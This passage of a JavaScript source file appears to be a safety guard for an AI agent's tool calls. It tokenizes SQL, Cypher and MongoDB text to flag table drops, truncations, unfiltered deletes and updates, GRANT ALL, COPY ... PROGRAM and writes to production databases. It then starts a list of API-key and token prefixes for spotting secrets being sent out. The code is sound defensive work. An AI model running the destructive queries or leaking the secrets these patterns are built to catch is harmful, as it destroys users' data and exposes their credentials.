    else if (CLIENT_DATABASE.test(previous)) out.push(...connectionNames(word, "the database", lookup));
  }
  for (const { text } of earlier) {
    const file = /^(?:source|\.)\s+["']?(\S*\.env[\w.-]*)/.exec(text)?.[1]; if (file) out.push({ what: "the file", value: file.split(/[\\/]/).pop() });
    const set = /^(?:export\s+|set\s+|\$env:)?(PG(?:HOST|DATABASE|SERVICE)|MYSQL_HOST|DATABASE_URL)\s*=\s*["']?([^"']+)/i.exec(text); if (set) out.push(...connectionNames(set[2].trim(), `the value of ${set[1]}`, lookup));
  }
  return out;
}
// Does the text change anything: rows, tables or rights? SELECT, SHOW, EXPLAIN and COPY ... TO do not.
function sqlChanges(sql) {
  return sqlReadings(sql).readings.some(tokens => {
    let start = 0;
    for (let i = 0; i < tokens.length; i++) {
      const token = tokens[i]; const before = tokens[i - 1]; const next = tokens[i + 1];
      if (isSign(token, ";") || isWord(token, /^GO$/)) { start = i + 1; continue; }
      if (token.kind !== "word" || isSign(before, ".")) continue;
      if (i === start && token.value === "EXPLAIN") { let end = i; let runs = false; while (end < tokens.length && !isSign(tokens[end], ";")) { runs ||= isWord(tokens[end], /^ANALY[SZ]E$/); end++; } if (!runs) { i = end - 1; continue; } }
      if (token.value === "COPY" ? i === start && tokens.slice(i).some(item => isWord(item, /^FROM$/)) : i === start && SQL_CHANGES.test(token.value) && next) return true;
      if (/^(INSERT|MERGE|REPLACE)$/.test(token.value) && isWord(next, /^INTO$/)) return true;
      if (token.value === "DELETE" && isWord(next, /^FROM$/)) return true;
      if (token.value === "UPDATE" && isSqlName(next) && !isWord(before, /^(ON|FOR|DO|KEY|NO|BEFORE|AFTER|OR|OF|GRANT|REVOKE)$/) && tokens.slice(i + 1).some(item => isWord(item, /^SET$/))) return true;
    }
    return false;
  });
}
const mongoChanges = code => /\.\s*(insert(One|Many)?|update(One|Many)?|replaceOne|delete(One|Many)|remove|save|bulkWrite|findOneAnd(Update|Delete|Replace)|findAndModify|renameCollection|createIndex(es)?|createCollection|drop\w*)\s*\(/.test(code.replace(SCRIPT_STRING, '""'));
// A database chosen in the text itself: USE production, \c production, db.getSiblingDB("production").
const chosenInText = text => [...text.matchAll(/(?:^|;)\s*use\s+[`"[]?([\w-]+)|\\c(?:onnect)?\s+["']?([\w-]+)|getSiblingDB\s*\(\s*["'`]([\w-]+)/gim)].map(match => ({ what: "the database", value: match[1] ?? match[2] ?? match[3] }));
const CONNECTION_FIELD = /^(database|db|dbname|databasename|databaseid|host|hostname|server|connection|connectionstring|connectionurl|connectionuri|databaseurl|dsn|url|uri|environment|env|branch|cluster|instance|project|projectname|datasource|profile)$/;
// The production database a call changes, as a sign to show, or null.
function productionChange({ tool, args, shell, queries }, { lookup, readFile } = {}) {
  for (const { text, mongo, names = [], file } of queries) {
    const sign = productionSign([...names, ...chosenInText(text ?? "")]); if (!sign) continue;
    if (file === undefined) { if (mongo ? mongoChanges(text) : sqlChanges(text)) return sign; continue; }
    const source = readFile?.(file); if (typeof source !== "string" || !source || (mongo ? mongoChanges(source) : sqlChanges(source))) return `${sign}, with the file ${file.split(/[\\/]/).pop()}`;
  }
  if (shell) return null;
  const texts = queryTexts(tool, args).filter(({ text, script }) => (script ? mongoChanges(text) : sqlChanges(text))); if (!texts.length) return null;
  const fields = fieldsOf(args).filter(([key, value]) => CONNECTION_FIELD.test(plainKey(key)) && typeof value === "string" && value.length < 500);
  return productionSign([...fields.flatMap(([key, value]) => connectionNames(value, `the ${plainKey(key)}`, lookup)), ...texts.flatMap(({ text }) => chosenInText(text)), ...(isMcpTool(tool) ? [{ what: "the tool", value: String(tool), weak: true }] : [])]);
}

// ---------- destructive SQL and database calls ----------
// Read from the query fields of a tool call (query, sql, statement, cypher, filter..., in nested objects and lists too) and
// from what a command line gives to a database client (psql -c, mysql -e, sqlite3 db "...", mongosh --eval, a pipe, a heredoc).
// The text is split into words, names, strings and comments first, so DROP TABLE inside a string is not a DROP TABLE.
// SQL put together at run time, and what a program sends through its own database driver, is not seen.
/** The rules, and what each one says about a call. */
export const DATABASE_RULES = Object.freeze({
  sql_drop: "drops a table, an index, a schema or a database",
  sql_truncate: "empties a whole table (TRUNCATE)",
  sql_delete_all: "deletes every row of a table (DELETE with no WHERE that narrows it)",
  sql_update_all: "rewrites every row of a table (UPDATE with no WHERE that narrows it)",
  sql_alter_drop: "removes part of a table (ALTER TABLE ... DROP)",
  sql_grant_all: "hands out every privilege (GRANT ALL)",
  sql_copy_program: "runs a program on the database server (COPY ... PROGRAM)",
  cypher_delete_all: "deletes every node or relationship of a kind (Cypher DELETE with no filter)",
  mongo_drop: "drops a MongoDB database, collection or index",
  mongo_delete_all: "deletes every document of a collection (an empty filter)",
  sql_production: "changes data in a database that looks like production",
});

// Databases disagree on quotes and comments: in MySQL a backslash escapes a quote, # starts a comment and "x" is a string; in
// PostgreSQL comments nest and $$ quotes. The same text is read in each way, and a finding in any of them counts.
const SQL_READINGS = [{}, { nested: true }, { mysql: true }];
const BEFORE_BRACKET_NAME = /^(FROM|UPDATE|TABLE|INDEX|DATABASE|SCHEMA|EXISTS|ONLY|TRUNCATE|DELETE|INTO|JOIN|\.|,)$/;
function sqlTokens(sql, { mysql = false, nested = false }) {
  const tokens = []; let depth = 0; let open = false; let at = 0;
  const push = (kind, value) => { tokens.push({ kind, value, depth }); };
  const match = pattern => { pattern.lastIndex = at; return pattern.exec(sql); };
  while (at < sql.length) {
    const ch = sql[at];
    if (/\s/.test(ch)) { at++; continue; }
    if ((mysql && ch === "#") || (sql.startsWith("--", at) && (!mysql || /^\s?$/.test(sql[at + 2] ?? "")))) { const end = sql.indexOf("\n", at); at = end < 0 ? sql.length : end; continue; }
    const live = match(/\/\*M?!\d*/y); // MySQL runs what stands inside /*! ... */
    if (live) { at += live[0].length; continue; }
    if (sql.startsWith("*/", at)) { at += 2; continue; }
    if (sql.startsWith("/*", at)) {
      let level = 1; at += 2;
      while (at < sql.length && level > 0) { if (sql.startsWith("*/", at)) { level--; at += 2; } else if (nested && sql.startsWith("/*", at)) { level++; at += 2; } else at++; }
      continue;
    }
    const dollar = mysql ? null : match(/\$(?:[A-Za-z_]\w*)?\$/y);
    if (dollar) {
      const from = at + dollar[0].length; const end = sql.indexOf(dollar[0], from);
      if (end < 0) open = true;
      push("text", sql.slice(from, end < 0 ? sql.length : end)); at = end < 0 ? sql.length : end + dollar[0].length;
      continue;
    }
    if (ch === "'" || ch === '"' || ch === "`") {
      const escapes = (mysql && ch !== "`") || (ch === "'" && /^e$/i.test(sql[at - 1] ?? "") && tokens[tokens.length - 1]?.value === "E");
      let end = at + 1; let value = "";
      for (; end < sql.length; end++) {
        if (escapes && sql[end] === "\\") { value += sql[++end] ?? ""; continue; }
        if (sql[end] === ch) { if (sql[end + 1] !== ch) break; end++; }
        value += sql[end];
      }
      if (end >= sql.length) open = true;
      push(ch === "'" || (mysql && ch === '"') ? "text" : "name", value); at = end + 1;
      continue;
    }
    const bracket = BEFORE_BRACKET_NAME.test(tokens[tokens.length - 1]?.value ?? "") ? match(/\[([^\]\n]{1,128})\]/y) : null;
    if (bracket) { push("name", bracket[1]); at += bracket[0].length; continue; }
    const number = match(/\d+(?:\.\d+)?(?![\p{L}\p{N}_])/uy);
    if (number) { push("number", String(Number(number[0]))); at += number[0].length; continue; }
    const word = match(/[\p{L}\p{N}_$@]+/uy);
    if (word) { push("word", word[0].toUpperCase()); at += word[0].length; continue; }
    const sign = match(/<=>|<>|!=|<=|>=|==|&&/y)?.[0] ?? ch;
    if (sign === ")") depth = Math.max(0, depth - 1);
    if (sign === ";") depth = 0;
    push("sign", sign);
    if (sign === "(") depth++;
    at += sign.length;
  }
  return { tokens, open };
}
function sqlReadings(sql) {
  const all = (/[\\#"$]|--|\/\*/.test(sql) ? SQL_READINGS : SQL_READINGS.slice(0, 1)).map(reading => sqlTokens(sql, reading));
  const closed = all.filter(reading => !reading.open); // a quote that never closes: the text was not meant to be read this way
  return { readings: (closed.length ? closed : all).map(reading => reading.tokens), closed: closed.length > 0 };
}

const isSign = (token, value) => token?.kind === "sign" && token.value === value;
const isWord = (token, pattern) => token?.kind === "word" && pattern.test(token.value);
const isSqlName = token => Boolean(token) && token.kind !== "sign" && token.kind !== "number";
// true or false for a condition with the same answer for every row (1=1, true, 'a'='a', id=id, x OR 1=1); null when it depends.
function constantCondition(list) {
  while (list.length > 1 && isSign(list[0], "(") && list.findIndex((token, at) => at > 0 && isSign(token, ")") && token.depth === list[0].depth) === list.length - 1) list = list.slice(1, -1);
  if (!list.length) return null;
  const level = list[0].depth;
  const split = (word, sign) => list.reduce((parts, token) => {
    if (token.depth === level && (isWord(token, word) || isSign(token, sign))) parts.push([]); else parts[parts.length - 1].push(token);
    return parts;
  }, [[]]);
  const either = split(/^OR$/, "");
  if (either.length > 1) { const values = either.map(constantCondition); return values.includes(true) ? true : values.every(value => value === false) ? false : null; }
  const both = split(/^AND$/, "&&");
  if (both.length > 1) { const values = both.map(constantCondition); return values.includes(false) ? false : values.every(value => value === true) ? true : null; }
  if (isWord(list[0], /^NOT$/) && list.length > 1) { const inner = constantCondition(list.slice(1)); return inner === null ? null : !inner; }
  if (list.length === 1) {
    const [{ kind, value }] = list;
    if (kind === "number") return Number(value) !== 0;
    if (kind === "text") return /^(t|true|y|yes|on)$/i.test(value) || Number(value) > 0;
    return kind !== "word" ? null : value === "TRUE" ? true : value === "FALSE" || value === "NULL" ? false : null;
  }
  const at = list.findIndex(token => token.depth === level && ((token.kind === "sign" && /^(=|==|<=>|<>|!=|<|>|<=|>=)$/.test(token.value)) || isWord(token, /^I?LIKE$/)));
  if (at <= 0 || at === list.length - 1) return null;
  const left = list.slice(0, at); const right = list.slice(at + 1); const sign = list[at].value;
  if (/LIKE$/.test(sign)) return right.length === 1 && right[0].kind === "text" && /^%+$/.test(right[0].value) && !isWord(left[left.length - 1], /^NOT$/) ? true : null;
  // A function can give two answers (random() = random()), so only plain operands are compared.
  if (left.length === right.length && !left.some(token => isSign(token, "(")) && left.every((token, index) => token.kind === right[index].kind && token.value === right[index].value)) return /=/.test(sign) && sign !== "!=";
  if (left.length !== 1 || right.length !== 1 || left[0].kind !== right[0].kind) return null;
  if (left[0].kind === "text") return sign === "<>" || sign === "!=" ? true : /^(=|==|<=>)$/.test(sign) ? false : null;
  if (left[0].kind !== "number") return null;
  const a = Number(left[0].value); const b = Number(right[0].value);
  return { "<>": a !== b, "!=": a !== b, "<": a < b, "<=": a <= b, ">": a > b, ">=": a >= b }[sign] ?? a === b;
}

const SQL_STARTS = /^(SELECT|INSERT|UPDATE|DELETE|DROP|TRUNCATE|ALTER|CREATE|MERGE|GRANT|REVOKE|EXEC|EXECUTE|GO)$/;
// The first destructive statement in one reading of the text, as a rule name, or null.
function sqlRule(tokens, nesting) {
  // Where the statement that starts at `from` ends: a semicolon, its closing parenthesis, or the next statement (T-SQL needs no semicolon).
  const endOf = from => {
    const { depth } = tokens[from];
    for (let i = from + 1; i < tokens.length; i++) {
      if (tokens[i].depth < depth || isSign(tokens[i], ";")) return i;
      if (tokens[i].depth === depth && isWord(tokens[i], SQL_STARTS) && !isSign(tokens[i - 1], ".") && !isSign(tokens[i + 1], "(")) return i;
    }
    return tokens.length;
  };
  // The first such word on the same level as the token before `from`.
  const find = (pattern, from, to) => { for (let i = from; i < to; i++) if (tokens[i].depth === tokens[from - 1].depth && isWord(tokens[i], pattern) && !isSign(tokens[i - 1], ".")) return i; return -1; };
  const everyRow = (from, to) => {
    const where = find(/^WHERE$/, from + 1, to);
    if (where < 0) return true;
    const stop = find(/^(RETURNING|LIMIT|ORDER|OPTION|GROUP|END)$/, where + 1, to);
    return constantCondition(tokens.slice(where + 1, stop < 0 ? to : stop)) === true;
  };

  let start = 0; let graph = false; let narrowed = false; let copies = false; let ran = false; // what the statement so far has
  for (let i = 0; i < tokens.length; i++) {
    const token = tokens[i]; const before = tokens[i - 1]; const next = tokens[i + 1];
    if (isSign(token, ";") || isWord(token, /^GO$/)) { start = i + 1; graph = narrowed = copies = false; continue; }
    if (isSign(token, "{")) narrowed = true;
    if (token.kind !== "word" || isSign(before, ".")) continue;
    if (token.value === "MATCH" && isSign(next, "(")) graph = true;
    if (token.value === "WHERE") narrowed = true;
    if (token.value === "COPY") copies = true;
    // EXPLAIN only shows the plan; EXPLAIN ANALYZE runs the statement.
    if (i === start && token.value === "EXPLAIN") {
      let end = i; let runs = false;
      while (end < tokens.length && !isSign(tokens[end], ";")) { if (isWord(tokens[end], /^ANALY[SZ]E$/)) runs = true; end++; }
      if (!runs) { i = end - 1; continue; }
    }
    if (token.value === "DROP") {
      if (isWord(tokens[start], /^ALTER$/) && isWord(tokens[start + 1], /^(TABLE|FOREIGN|EXTERNAL)$/)) return "sql_alter_drop";
      if (isWord(next, /^(TABLE|DATABASE|SCHEMA|INDEX)$/) && isSqlName(tokens[i + 2])) return "sql_drop";
    } else if (token.value === "TRUNCATE") {
      if (isSqlName(next) && !isWord(next, /^(ON|OR|FROM|AS)$/) && !isWord(before, /^(BEFORE|AFTER|OR|SELECT|GRANT|REVOKE)$/)) return "sql_truncate";
    } else if (token.value === "DELETE") {
      if (isWord(before, /^(ON|FOR|BEFORE|AFTER|OR|OF|GRANT|REVOKE)$/) || !next || isWord(next, /^(ON|OR|WHEN)$/)) continue;
      if (graph) { if (!narrowed) return "cypher_delete_all"; continue; }
      const end = endOf(i);
      // DELETE FROM t, DELETE t FROM t JOIN ..., DELETE TOP (10) FROM t; without FROM (T-SQL, Oracle) only at the start of a statement.
      const from = find(/^FROM$/, i + 1, end);
      if ((from >= 0 ? isSqlName(tokens[from + 1]) : i === start && isSqlName(next)) && everyRow(i, end)) return "sql_delete_all";
    } else if (token.value === "UPDATE") {
      // ON CONFLICT DO UPDATE SET, ON DUPLICATE KEY UPDATE and WHEN MATCHED THEN UPDATE SET change only the rows they matched.
      if (isWord(before, /^(ON|FOR|DO|KEY|NO|BEFORE|AFTER|OR|OF|GRANT|REVOKE)$/) || !next || isWord(next, /^SET$/)) continue;
      const end = endOf(i);
      if (find(/^SET$/, i + 1, end) >= 0 && everyRow(i, end)) return "sql_update_all";
    } else if (token.value === "GRANT") {
      if (isWord(next, /^ALL$/)) return "sql_grant_all";
    } else if (token.value === "PROGRAM") {
      if (copies && isWord(before, /^(TO|FROM)$/) && next?.kind === "text") return "sql_copy_program";
    } else if (!ran && nesting < 3 && (/^(EXEC|EXECUTE|PREPARE|SP_EXECUTESQL)$/.test(token.value) || (token.value === "DO" && i === start))) {
      ran = true; // SQL that runs from a string: EXEC('...'), EXECUTE IMMEDIATE '...', DO $$ ... $$
      for (const item of tokens) if (item.kind === "text") { const found = sqlFinding(item.value, nesting + 1); if (found) return found; }
    }
  }
  return null;
}
function sqlFinding(sql, nesting = 0) {
  for (const tokens of sqlReadings(sql).readings) { const found = sqlRule(tokens, nesting); if (found) return found; }
  return null;
}

// db.dropDatabase(), db.users.drop(), db.users.deleteMany({}), db.runCommand({ drop: "users" }) in the text of a script.
const SCRIPT_STRING = /"(?:[^"\\\n]|\\.)*"|'(?:[^'\\\n]|\\.)*'|`(?:[^`\\]|\\.)*`/g;
function mongoFinding(source, sure) {
  const uncommented = source.replace(new RegExp(String.raw`/\*(?:[\s\S]*?\*/|[\s\S]*$)|//[^\n]*|${SCRIPT_STRING.source}`, "g"), part => (part.startsWith("/") ? " " : part));
  const code = uncommented.replace(SCRIPT_STRING, '""');
  if (!sure && !/\bdb\s*(\.|\[)|\bgetSiblingDB\s*\(/.test(code)) return null;
  if (/\.\s*drop(Database|Collection|Index(es)?)?\s*\(/.test(code) || /\b(run|admin)Command\s*\(\s*\{\s*["'`]?drop(Database|Indexes)?["'`]?\s*:/.test(uncommented)) return "mongo_drop";
  return /\.\s*(deleteMany|remove)\s*\(\s*(\{\s*\}\s*)?[,)]/.test(code) ? "mongo_delete_all" : null;
}

// Fields that hold a query. `query`, `filter` and `statement` also hold search words, so in a tool that is not named after a
// database their text has to be SQL from its first word: prose that mentions "drop table" is not.
const DB_TOOL = /sql|postgres|maria|mongo|database|supabase|planetscale|clickhouse|bigquery|snowflake|redshift|duckdb|cockroach|neo4j|cypher|oracle|warehouse|(^|[^a-z])(db|pg|d1|neon|turso)([^a-z]|$)/i;
const LOOKUP_TOOL = /(^|[^a-z])(search|docs?|help|ask|chat)([^a-z]|$)/i;
const DB_FIELD = /^(query|queries|statements?|filter|querystring|querytext|rawquery|sql\w*|rawsql|cypher\w*|ddl)$/;
const SQL_ONLY_FIELD = /^(sql\w*|rawsql|cypher\w*|ddl)$/;
const DB_TOOL_FIELD = /^(code|script|expression|commands?|eval|js|javascript|input|text|body|migration|operation)$/; // in a database tool
const WRAPPER_FIELD = /^(params?|parameters|arguments|args|input|options|request|payload)$/;
const QUERY_TEXT_FIELD = /^(text|raw|string|value|source)$/; // { query: { text: "SELECT ..." } }
const SQL_SHAPE = new RegExp(String.raw`^(?:\s|--[^\n]*(?:\n|$)|/\*[\s\S]*?\*/|[(;])*(?:`
  + String.raw`select\s[\s\S]*\bfrom\b|select\s+[\d'"*(@\w]+\s*(?:[;,(]|$)|with\s+(?:recursive\s+)?["\w]+\s*(?:\([^)]*\)\s*)?as\s+(?:\w+\s+)*\(|explain\s|begin\s*;|begin\s+(?:tran|work)|start\s+transaction|`
  + String.raw`insert\s+into\s|merge\s+into\s|create\s+(?:or\s+replace\s+)?(?:table|index|view|function|schema|database|unique|temp)|alter\s+(?:table|schema|database|role|user)\s|update\s[^;]*?\sset\s+(?:\([^)]*\)|[^\s=]+)\s*=|set\s+\w+\s*(?:=|to\s)|`
  + String.raw`delete\s+from\s+[^\s;]+\s*(?:$|;|where\b|using\b|returning\b|limit\b|as\b|\w+\s+where\b|--|/\*)|drop\s+(?:table|database|schema|index)\s+(?:concurrently\s+)?(?:if\s+exists\s+)?[^\s;,]+\s*(?:$|[;,(]|cascade\b|restrict\b|purge\b|on\s|with\s*\(|--|/\*)|`
  + String.raw`truncate\s+(?:table\s+)?(?:only\s+)?[^\s;,]+\s*(?:$|[;,]|cascade\b|restrict\b|restart\b|continue\b|--|/\*)|grant\s+[\s\S]*\sto\s|\\?copy\s[\s\S]*\s(?:to|from)\s|do\s+\$|exec(?:ute)?\s*(?:\(|immediate\b|sp_|')|match\s*\()`, "i");
// SQL from its first word, or after a semicolon ("id = 1; DROP TABLE users").
const looksLikeSql = text => SQL_SHAPE.test(text) || (text.includes(";") && text.split(";").slice(1).some(part => SQL_SHAPE.test(part)));
const SQL_FIRST_WORD = /^\W*(select|with|explain|show|describe|desc|values|table|pragma|insert|update|delete|replace|merge|create|alter|drop|truncate|set|use|begin|start|commit|call|analyze|vacuum|grant|revoke|copy|do|match|optional)\b/i;
const SQL_CHANGES = /^(INSERT|UPDATE|DELETE|DROP|TRUNCATE|ALTER|CREATE|MERGE|REPLACE|GRANT|REVOKE|EXEC|EXECUTE|CALL|DO|COPY)$/;

// Every text of a call that is a query: { text, script (a Mongo shell script), holder, key (where it stands) }.
function queryTexts(tool, args) {
  const name = String(tool ?? "");
  const database = DB_TOOL.test(name) && !LOOKUP_TOOL.test(name.replace(/([a-z0-9])([A-Z])/g, "$1_$2"));
  const out = [];
  const take = (text, field, holder, key) => {
    if (typeof text !== "string" || !text.trim()) return;
    if (database || SQL_ONLY_FIELD.test(field) || looksLikeSql(text) || mongoFinding(text, false)) out.push({ text, script: /mongo/i.test(name), holder, key });
  };
  // `within`: the query field this object stands in; `top`: an argument of the tool itself, not a value inside its data.
  const visit = (node, depth, within, top) => {
    if (depth > 8 || node === null || typeof node !== "object") return;
    for (const [key, item] of Object.entries(node)) {
      const field = Array.isArray(node) ? within : plainKey(key);
      const holds = within === "filter" && !Array.isArray(node) ? SQL_ONLY_FIELD.test(field) // the values of a Mongo filter are data
        : DB_FIELD.test(field) || (database && top && DB_TOOL_FIELD.test(field)) || (DB_FIELD.test(within) && QUERY_TEXT_FIELD.test(field));
      const inner = parsed(item);
      if (inner !== null && typeof inner === "object") visit(inner, depth + 1, holds ? field : within === "filter" ? within : "", top && WRAPPER_FIELD.test(field));
      else if (holds) take(item, DB_FIELD.test(field) ? field : within, node, key);
    }
  };
  const whole = parsed(args);
  if (typeof whole === "string") take(whole, "query", null, null); else visit(whole, 0, "", true);
  return out;
}
// A tool that is the operation itself: drop-database, dropCollection, delete-many with an empty filter.
function databaseToolRule(tool, args) {
  const name = String(tool ?? "").replace(/([a-z0-9])([A-Z])/g, "$1_$2").toLowerCase();
  const own = name.split(/__|:/).pop() ?? "";
  if (DB_TOOL.test(name) && /(^|[^a-z])drop[^a-z]?(database|db|collection|table|schema|index)/.test(own)) return /mongo|collection/.test(name) ? "mongo_drop" : "sql_drop";
  const fields = parsed(args);
  if (!/(^|[^a-z])delete[^a-z]?many([^a-z]|$)/.test(own) || fields === null || typeof fields !== "object") return null;
  const filter = Object.entries(fields).find(([key]) => /^(filter|query|selector|where)$/.test(plainKey(key)));
  const value = filter ? parsed(filter[1]) : null;
  const all = filter ? value !== null && typeof value === "object" && !Object.keys(value).length : DB_TOOL.test(name) && Object.keys(fields).some(key => plainKey(key) === "collection");
  return all ? "mongo_delete_all" : null;
}

const DB_CLIENT = /^(?:[^\s"']*[\\/])?(psql|mysql|mariadb|sqlite3|duckdb|sqlcmd|mongosh|mongo)(?:\.exe)?$/i;
// The database client a simple command starts, also behind docker exec, kubectl exec and similar, and its arguments.
function clientCall(segment) {
  const { program } = invocation(segment);
  if (READ_ONLY_PROGRAM.test(program) || /^(git|gh)$/.test(program)) return null;
  const words = shellWordsAt(segment);
  const at = words.findIndex(word => DB_CLIENT.test(word.value));
  return at < 0 ? null : { mongo: /mongo(sh)?(\.exe)?$/i.test(words[at].value), words: words.slice(at + 1), before: words.slice(0, at).map(word => word.value) };
}
// -c "...", --command="...", -Atc"...": letters in front of glued text can be flags of their own, so every split is read.
const clientTexts = word => [word.replace(/^--[\w-]+=/, ""),
  ...(/^-[A-Za-z][\s\S]*\s/.test(word) ? [...word.slice(1, 9)].flatMap((letter, index) => (/[ceqQ]/.test(letter) ? [word.slice(index + 2)] : [])) : [])];
// Bodies of heredocs: a query for a database client, a script for a shell, data for anything else.
function heredocs(source, lookup) {
  const lines = source.split(/\r?\n/); const rest = []; const queries = []; const scripts = []; const bodies = [];
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    rest.push(line);
    for (const [, , mark] of line.matchAll(/(?<!<)<<-?\s*(["']?)([A-Za-z_][\w-]*)\1/g)) {
      const end = lines.findIndex((other, at) => at > i && other.trim() === mark);
      if (end < 0) break;
      const body = lines.slice(i + 1, end).join("\n"); const parts = commandSegments(line);
      bodies.push({ line, body });
      const client = parts.map(clientCall).find(Boolean);
      if (client) queries.push({ text: body, mongo: client.mongo, names: clientNames(client, wholeParts(rest.slice(0, -1).join("\n")), lookup) });
      else if (parts.some(part => /^((ba|z|da|k)?sh|ssh)$/.test(invocation(part).program))) scripts.push(body);
      i = end;
    }
  }
  return { rest: rest.join("\n"), queries, scripts, bodies };
}
// Every query a command line gives to a database client.
function shellQueries(source, depth = 0, lookup = undefined) {
  const { rest, queries, scripts } = heredocs(String(source), lookup);
  const parts = commandParts(rest);
  parts.forEach((part, index) => {
    const client = clientCall(part.text);
    if (!client) return;
    const names = clientNames(client, parts.slice(0, index), lookup); const words = client.words.map(word => word.value);
    for (const word of client.words) for (const text of clientTexts(word.value)) queries.push({ text, mongo: client.mongo, names });
    // A file of statements: -f x.sql, < x.sql, .read x.sql, cat x.sql | psql.
    for (const [at, word] of words.entries()) { const file = /^(?:--file=|-f|-i|<)?["']?([^\s"'<=]+\.(?:sql|js))["']?$/.exec(word)?.[1]; if (file && (/^(--file=|-f|-i|<)/.test(word) || /^(-f|-i|--file|<)$/.test(words[at - 1] ?? "") || client.mongo)) queries.push({ text: "", mongo: client.mongo, names, file }); }
    for (const [, file] of words.join("\n").matchAll(/(?:\\i|\.read|\bsource)\s+["']?([^\s"';]+\.sql)/g)) queries.push({ text: "", mongo: client.mongo, names, file });
    const giver = index > 0 && parts[index - 1].op === "|" ? parts[index - 1].text : ""; // echo "..." | psql, "..." | psql
    if (/^(echo|printf|write-output)$/.test(invocation(giver).program) || /^["']/.test(giver)) queries.push({ text: shellTokens(giver.replace(/^[\w-]+(?=\s)/, "")).filter(word => !/^-\w+$/.test(word)).join(" "), mongo: client.mongo, names });
    if (/^(cat|type|gc|get-content)$/.test(invocation(giver).program)) for (const file of shellTokens(invocation(giver).rest)) if (/\.sql$/i.test(file)) queries.push({ text: "", mongo: client.mongo, names, file });
  });
  if (depth < 4) for (const inner of [...scripts, ...nestedCommands(rest)]) queries.push(...shellQueries(inner, depth + 1, lookup));
  return queries;
}

/** The destructive database operation a call asks for, or null. Reads the query fields of a tool call and what shell commands give
 *  to database clients. A change that is fine elsewhere is reported for a database that looks like production (sql_production).
 *  `lookup(name)` gives the value of an environment variable, `readFile(path)` the text of a .sql file; without them only names count.
 *  @param {{ tool?: string, args?: unknown }} [call] @param {{ lookup?: (name: string) => string | undefined, readFile?: (path: string) => string | null }} [options]
 *  @returns {{ rule: string, what: string } | null} */
export function databaseMutation({ tool = "", args } = {}, options = {}) {
  const command = isMcpTool(tool) ? null : shellCommand(tool, args);
  if (command === null && FILE_WRITE_TOOL.test(String(tool)) && !isMcpTool(tool)) return null;
  const lines = command !== null ? [command] : isMcpTool(tool) ? mcpFields(tool, args).commands.map(item => item.line) : [];
  let rule = command === null ? databaseToolRule(tool, args) : null;
  const queries = lines.flatMap(line => shellQueries(line, 0, options.lookup));
  for (const { text, mongo } of queries) rule ??= mongo ? mongoFinding(text, true) : sqlFinding(text);
  for (const { text, script } of command === null ? queryTexts(tool, args) : []) rule ??= mongoFinding(text, script) ?? sqlFinding(text);
  if (rule) return { rule, what: DATABASE_RULES[rule] };
  const sign = productionChange({ tool, args, shell: command !== null, queries }, options);
  return sign ? { rule: "sql_production", what: `${DATABASE_RULES.sql_production} (${sign})` } : null;
}
/** sql_guard and secret_guard: true or { mode: "enforce" } refuses the call; otherwise it is a question. @param {unknown} value */
export const enforces = value => value === true || (value !== null && typeof value === "object" && value.mode === "enforce");
export const refusesSql = enforces;

// SQL that was read to its end and does nothing on the list. A delete that names a backup stays a question, as everywhere else.
function harmlessSql(text) {
  if (!SQL_FIRST_WORD.test(text)) return false;
  const { readings, closed } = sqlReadings(text);
  if (!closed || sqlFinding(text)) return false;
  return !/backup/i.test(text) || !readings.some(tokens => tokens.some(token => isWord(token, SQL_CHANGES)));
}
/** A command line without the queries that were read and found harmless, so that words inside them ("drop table" in a string)
 *  do not match the plain-text patterns. Everything else stays, commands inside $(...) too. @param {string} command @returns {string} */
export function withoutHarmlessSql(command) {
  let out = ""; let cursor = 0; let seen = 0;
  for (const { text } of commandParts(command)) {
    const start = command.indexOf(text, seen);
    if (start < 0) continue;
    seen = start + text.length;
    const client = clientCall(text);
    for (const word of client && !client.mongo ? client.words : []) {
      if (!harmlessSql(word.value.replace(/^--[\w-]+=/, ""))) continue;
      out += `${command.slice(cursor, start + word.start)}''${nestedCommands(text.slice(word.start, word.end)).map(inner => `\n${inner}\n`).join("")}`;
      cursor = start + word.end;
    }
  }
  return out + command.slice(cursor);
}
// The arguments as the destructive patterns read them: without harmless queries, and for the SQL patterns (`sql`) also without
// the prose of an MCP call (a message, an issue body, search words, file contents, the values of a Mongo filter), unless that
// text is SQL from its first word.
function patternText(tool, args, sql) {
  const mcp = isMcpTool(tool);
  const command = mcp ? null : shellCommand(tool, args);
  if (command !== null) return command ? scanText(args).split(command).join(withoutHarmlessSql(withoutData(command))) : scanText(args);
  const known = queryTexts(tool, args).filter(query => query.holder && harmlessSql(query.text));
  const database = DB_TOOL.test(String(tool)) && !LOOKUP_TOOL.test(String(tool));
  const isProse = field => !database && (TEXT_FIELD.test(field) || (DB_FIELD.test(field) && !SQL_ONLY_FIELD.test(field)));
  const read = (value, depth, inFilter) => {
    if (value === null || typeof value !== "object" || depth > 6) return scanText(value, depth);
    return Object.entries(value).map(([key, item]) => {
      const field = plainKey(key); const name = Array.isArray(value) ? "" : `${key}: `;
      if (typeof item !== "string") return name + read(item, depth + 1, inFilter || field === "filter");
      if (known.some(query => query.holder === value && query.key === key) || (sql && mcp && (inFilter || (isProse(field) && !looksLikeSql(item))))) return name;
      return name + (mcp && COMMAND_FIELD.test(field) ? withoutHarmlessSql(item) : item);
    }).join("\n");
  };
  return read(args, 0, false);
}

// ---------- secrets on their way out, and secrets written into files ----------
// Two questions about one call. Does it send a secret off the machine: a key-shaped token, or the contents of a credential file,
// in a network, git or gh command or in the arguments of an MCP tool? Does it write a token into a file that is not a place for
// secrets? Fixed patterns over the text of the call: a key without a known shape, an encoded or split value, and a file that was
// copied under another name first are not seen. A token is never repeated in an answer, only its kind and public prefix.
// [prefix, what it is, also looked for in files]. Test keys and browser keys are normal in source code.
const TOKEN_KINDS = [
  [/^sk-ant-/, "an Anthropic API key", true], [/^sk-(?:proj|svcacct|admin)-/, "an OpenAI API key", true], [/^sk-/, "an API key", false],
  [/^AKIA/, "an AWS access key ID", true], [/^gh[pousr]_/, "a GitHub token", true], [/^github_pat_/, "a GitHub token", true], [/^xox[a-z]-/, "a Slack token", true],
  [/^(?:sk|rk)_live_/, "a Stripe live key", true], [/^(?:sk|rk)_test_/, "a Stripe test key", false], [/^whsec_/, "a webhook signing secret", true],
  [/^AIza/, "a Google API key", false], [/^glpat-/, "a GitLab token", true], [/^npm_/, "an npm token", true], [/^-----BEGIN /, "a private key", true],
];
const PLACEHOLDER_WORD = /example|placeholder|redacted|dummy|change[_-]?me|replace[_-]?me|your(?=[_-]|api|key|token|secret)/i;
